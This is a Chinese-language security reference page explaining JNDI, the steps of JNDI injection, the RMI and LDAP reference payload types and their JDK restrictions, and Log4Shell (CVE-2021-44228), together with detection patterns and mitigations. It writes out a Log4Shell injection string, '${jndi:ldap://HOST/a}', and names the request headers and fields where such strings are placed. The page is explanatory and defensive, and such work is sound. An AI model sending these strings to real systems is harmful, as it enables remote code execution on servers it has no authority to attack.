JNDI
========================================

简介
----------------------------------------
JNDI(Java Naming and Directory Interface，Java命名和目录接口)是为Java应用程序提供命名和目录访问服务的API，允许客户端通过名称发现和查找数据、对象，用于提供基于配置的动态调用。这些对象可以存储在不同的命名或目录服务中，例如RMI、CORBA、LDAP、DNS等。

其中Naming Service类似于哈希表的K/V对，通过名称去获取对应的服务。Directory Service是一种特殊的Naming Service，用类似目录的方式来存取服务。

|jndiarch|

JNDI注入
----------------------------------------
JNDI注入是2016年由pentester在BlackHat USA上的 ``A Journey From JNDI LDAP Manipulation To RCE`` 议题提出的。

其攻击过程如下

1. 攻击者将Payload绑定到攻击者的命名/目录服务中
2. 攻击者将绝对URL注入易受攻击的JNDI查找方法
3. 应用程序执行查找
4. 应用程序连接到攻击者控制的JNDI服务并返回Payload
5. 应用程序解码响应并触发有效负载

攻击载荷
----------------------------------------
JDNI主要有几种攻击载荷：

- CORBA
- IOR
- JNDI Reference
- LDAP
- Remote Location
- Remote Object
- RMI
- Serialized Object

RMI Remote Object
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
攻击者实现一个RMI恶意远程对象并绑定到RMI Registry上，将编译后的RMI远程对象类放在HTTP/FTP/SMB等服务器上。其中Codebase地址由远程服务器的 ``java.rmi.server.codebase`` 属性设置，供受害者的RMI客户端远程加载。

利用条件如下：

- RMI客户端的上下文环境允许访问远程Codebase。
- 属性 ``java.rmi.server.useCodebaseOnly`` 的值为false。

其中JDK 6u45、7u21后，``java.rmi.server.useCodebaseOnly`` 的值默认为true。

RMI + JNDI Reference
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
攻击者通过RMI服务返回一个JNDI Naming Reference，受害者解码Reference时会去攻击者指定的远程地址加载Factory类。这种方式原理上并非使用RMI Class Loading机制，因此不受 ``java.rmi.server.useCodebaseOnly`` 系统属性的限制。但是在JDK 6u132, JDK 7u122, JDK 8u113 后限制了Naming/Directory服务中JNDI Reference远程加载Object Factory类的特性。系统属性 ``com.sun.jndi.rmi.object.trustURLCodebase`` 、 ``com.sun.jndi.cosnaming.object.trustURLCodebase`` 的默认值变为false，即默认不允许从远程的Codebase加载Reference工厂类。

LDAP + JNDI Reference
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
Java的LDAP可以在属性值中存储特定的Java对象，且LDAP服务的Reference远程加载Factory类不受 ``com.sun.jndi.rmi.object.trustURLCodebase`` 、``com.sun.jndi.cosnaming.object.trustURLCodebase`` 等属性的限制，适用范围更广。

Log4Shell（CVE-2021-44228）
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
Log4j2 在记录日志时会解析消息中的 ``${...}`` 表达式（Lookup 机制）。当用户可控内容被记录时，攻击者写入 ``${jndi:ldap://HOST/a}`` 即可触发 JNDI 查询并加载远程对象，形成命令执行。

影响范围：log4j-core 2.0-beta9 至 2.14.1。2.15.0 起逐步修复，后续还存在 CVE-2021-45046、CVE-2021-45105、CVE-2021-44832 等衍生问题，修复时应直接升级到当前维护版本的修复版。

利用条件：

- 被记录的内容包含攻击者可控输入
- 目标可出网访问攻击者的 LDAP / RMI 服务
- 目标 JDK 允许远程加载，或可借助本地 gadget 完成利用（高版本 JDK 常见做法）

常见入口：``User-Agent``、``X-Forwarded-For``、URL 路径、登录失败的用户名、设备上报字段。由于日志组件通常位于调用链底层，这类入口往往比业务参数更隐蔽。

检测要点：

- 日志与流量中出现 ``${jndi:``、``${lower:``、``${env:``、``${sys:`` 等表达式
- 异常的 LDAP / RMI / DNS 外联，且时间点与日志写入吻合
- 服务器进程主动连接陌生 389 / 636 / 1099 端口

缓解：

- 升级到修复版本
- 临时缓解：移除 ``JndiLookup`` 类，或设置 ``log4j2.formatMsgNoLookups=true``\ （2.10 及以上可用）
- 限制服务器出网，禁止向非必要目标发起 LDAP / RMI 连接
- 对历史日志做回溯排查

除 Log4j2 之外，Fastjson、部分中间件与报表组件也存在“字符串被二次解析”的入口，排查思路一致：找到把用户输入当作表达式或类名求值的代码路径。

.. |jndiarch| image:: ../../images/jndiarch.png
